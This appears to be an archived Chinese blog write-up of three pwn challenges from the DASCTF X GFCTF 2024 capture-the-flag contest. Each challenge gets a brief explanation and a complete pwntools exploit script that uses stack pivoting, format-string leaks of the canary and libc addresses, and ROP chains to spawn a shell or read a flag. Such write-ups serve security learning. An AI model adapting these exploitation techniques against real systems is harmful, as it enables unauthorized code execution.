---
title: DASCTF X GFCTF 2024 | 四月开启第一局 - PWN WriteUp
author: blog
blog_name: 0xAkyOI's Blog
blog_url: https://blog.akyuu.space/
source_url: https://blog.akyuu.space/blog/das24-04
published_at: '2024-04-22'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Pwn
- WriteUp
- Competitions
summary: '[DASCTF X GFCTF 2024 | 四月开启第一局] pwnwp Control IDA识别有点问题，重新识别后是个静态链接的题目。能拿到syscall的地址，而且没有开沙箱，所以想到直接syscall来execve(''/bin/sh'',0,0).
  利用栈溢出漏洞就需要通过exception的catch。但是'
license: 版权归原作者所有
content_hash: sha256:9e252c9dfb22981fc3586c2b3ec346b8135bdd721b657624476d90eca1e03a20
---

> **原文标题**：DASCTF X GFCTF 2024 | 四月开启第一局 - PWN WriteUp
> **作者 / 博客**：blog（[0xAkyOI's Blog](https://blog.akyuu.space/)）
> **原文链接**：<https://blog.akyuu.space/blog/das24-04>
> **发布日期**：2024-04-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2024-04-22·[Competitions](/categories/Competitions/)[Pwn](/tags/Pwn/)[WriteUp](/tags/WriteUp/)[Competitions](/tags/Competitions/)

# [DASCTF X GFCTF 2024 | 四月开启第一局] pwn_wp[#](#dasctf-x-gfctf-2024--四月开启第一局-pwn_wp)

## Control[#](#control)

IDA识别有点问题，重新识别后是个静态链接的题目。能拿到syscall的地址，而且没有开沙箱，所以想到直接syscall来execve(‘/bin/sh’,0,0).
利用栈溢出漏洞就需要通过exception的catch。但是好像程序定位catch段是依靠ret的地址的，所以程序返回地址就不能修改了，所以只修改一个rbp指向的数值就栈迁移了。
但是迁移到gift那里0x10太小，所以看到main函数读取gift的时候是先设置rdx之后再设置的rdi和rsi，所以直接从0x402221那里开始执行就行。
同时程序有一个gadget就是mov rdx,QWORD PTR [rsi-0x8]; mov QWORD PTR [rdi-0x8],rdx; ret;
而且此时程序的[rsi-0x8]=0x91，于是就能把rdx赋值为0x91，之后就能接着往gift之后ROP链子了，自然就get shell了。

```python
# sudo sysctl -w kernel.randomize_va_space=0
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='amd64',os='linux')
context.terminal=['tmux','splitw','-h']

pwn = './control'
p=remote('node5.buuoj.cn',29425)
#p=process(['./ld-2.31.so', pwn], env={"LD_PRELOAD":'./libc-2.31.so'})
# p=process('./control')

#elf=ELF(pwn)
#libc=ELF('./libc.so.6')
pop_rdi=0x401c72
pop_rsi=0x405285
pop_rdx=0x401aff
pop_rax=0x462c27
syscall=0x40161e
gift=0x4D3350
read_a=0x402221
mov_rdx_91=0x446200
p.recvuntil('Gift>')
payload1=p64(mov_rdx_91)+p64(read_a)
p.send(payload1)
p.recvuntil('How much do you know about control?')
payload2=b'a'*0x70+p64(gift-8)+p64(0x402237)
p.send(payload2)
payload3=b'\x00'*8+p64(pop_rdi)+p64(0x4d33a8)+p64(pop_rsi)+p64(0)+p64(pop_rdx)+p64(0)+p64(pop_rax)+p64(0x3b)+p64(syscall)+p64(0)+b"/bin/sh\x00"
pause()
p.send(payload3)
p.interactive()
```

## Exception[#](#exception)

格式化字符串漏洞可以拿到libc基址，elf基址，栈地址和函数的canary。之后就是正常栈溢出打就行。

```python
# sudo sysctl -w kernel.randomize_va_space=0
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='amd64',os='linux')
context.terminal=['tmux','splitw','-h']

pwn = './exception'
p=remote('node5.buuoj.cn',29424)
#p=process(['./ld-2.31.so', pwn], env={"LD_PRELOAD":'./libc-2.31.so'})
# p=process('./exception')
# gdb.attach(p,'b *$rebase(0x01448)')
#elf=ELF(pwn)
#libc=ELF('./libc.so.6')
off=6
p.sendlineafter("please tell me your name",'%7$p%8$p%9$p%11$p')
# canary stack  elf    libc
#
p.recvuntil('0x')
can=int(p.recv(16),16)
p.recv(2)
stk_base=int(p.recv(12),16)-(0x7ffd6eb95250-0x7ffd6eb77000)
p.recv(2)
elf_base=int(p.recv(12),16)-(0x6385d7ede480-0x6385d7edd000 )
p.recv(2)
libc_base=int(p.recv(12),16)-(0x7751f3bac083-0x7751f3b88000)

print(hex(can))
print(hex(stk_base))
print(hex(elf_base))
print(hex(libc_base))
sh=libc_base+0x1b45bd
syst=libc_base+0x52290
pop_rdi=libc_base+0x023b6a
pop_rsi=libc_base+0x2601f
pop_rdx2=libc_base+0x15fae6
p.recvuntil("where is the stack")
p.recvuntil('0x')
addr=int(p.recv(12),16)
bp=addr-(0x7fff2b69c5d0)+0x7fff2b69c670
pay=b'a'*0x68+p64(can)+p64(bp)+p64(elf_base+0x1408)+p64(0)+p64(can)+p64(0)*3+p64(elf_base+0x101a)+p64(pop_rdi)+p64(sh)+p64(pop_rsi)+p64(0)+p64(pop_rdx2)+p64(0)*2+p64(libc_base+0xE3170)
p.sendlineafter("How much do you know about exception?",pay)
p.interactive()
```

## dynamic_but_static[#](#dynamic_but_static)

远程libc版本和附件的libc版本不一样，经过查偏移之后得到只有open64函数的偏移不同，所以只要在本地payload基础上改一个open64的地址就行。
正常栈溢出，但是为了防止之后的payload被过滤，自己栈迁移写了read函数再次读入payload并且执行。

```python
# sudo sysctl -w kernel.randomize_va_space=0
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='amd64',os='linux')
context.terminal=['tmux','splitw','-h']

pwn = './pwn'
p=remote('node5.buuoj.cn',25842)
#p=process(['./ld-2.31.so', pwn], env={"LD_PRELOAD":'./libc-2.31.so'})
# p=process('./pwn')

#elf=ELF(pwn)
#libc=ELF('./libc.so.6')
# gdb.attach(p,'b *0x401482')
pop_rdi=0x401381
puts=0x4010d0
main=0x401386
read_a=0x401100
setbuf=0x404038
off=0x87fe0
pop_rbp=0x4011ed
lr=0x401482
payload=p64(pop_rdi)+p64(setbuf)+p64(puts)+p64(pop_rdi)+p64(0)+p64(main)
p.sendline(b'a'*0x38+payload)
libc_base=u64(p.recv(6)+b'\x00\x00')-(0x00007ffff7c87fe0-0x7ffff7c00000)
pop_rsi=libc_base+0x2be51
pop_rdx=libc_base+0x0796a2
open64=libc_base+	0x1146d0
write_a=libc_base+0x114680
sendfile=libc_base+0x118f80
read1=libc_base+0x1145e0
print(hex(libc_base))
push_rax=libc_base+0x41563
pop_rax=libc_base+0x045eb0
opendir=libc_base+0xe6280
readdir=libc_base+0xe6680
syscall=libc_base+0x114059
newbuf=0x404000+0x500
open_rdi=0x0FFFFFF9C
gad=libc_base+0x1194fe
payload=b'a'*0x38+p64(pop_rdi)+p64(0)+p64(pop_rsi)+p64(newbuf)+p64(pop_rdx)+p64(0x500)+p64(read_a)+p64(pop_rbp)+p64(newbuf)+p64(lr)
pause()
val=0x407c20
p.sendline(payload)
getrax=paylaod=b'./flag\x00\x00'+p64(pop_rdi)+p64(newbuf)+p64(pop_rsi)+p64(0)+p64(open64)+p64(pop_rdi)+p64(0)+p64(pop_rsi)+p64(newbuf+0x100)+p64(pop_rdx)+p64(0x500)+p64(read_a)+p64(pop_rbp)+p64(newbuf+0x100)+p64(lr)
pause()
p.sendline(getrax)
pause()
pay=p64(newbuf+0x400)+p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(newbuf-0x50)+p64(pop_rdx)+p64(0x100)+p64(read_a)+p64(pop_rdi)+p64(newbuf-0x50)+p64(puts)
p.sendline(pay)
p.interactive()
```

↑ 返回顶部
